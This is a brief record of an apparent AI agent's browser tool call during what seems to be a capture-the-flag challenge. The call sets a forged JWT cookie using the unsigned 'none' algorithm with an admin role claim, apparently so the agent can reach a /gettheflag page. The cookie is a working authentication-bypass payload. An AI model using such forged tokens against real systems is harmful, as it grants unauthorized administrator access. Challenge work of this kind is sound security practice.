# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 设置cookie成功后导航/gettheflag快照检索flag","directly_call_identifier":"browser_set_admin_cookie","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","js":"document.cookie = 'token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.; Path=/'; return JSON.stringify({cookie: document.cookie, url: location.href});","op":"eval","session":"ai-browser","timeout":15}}
```

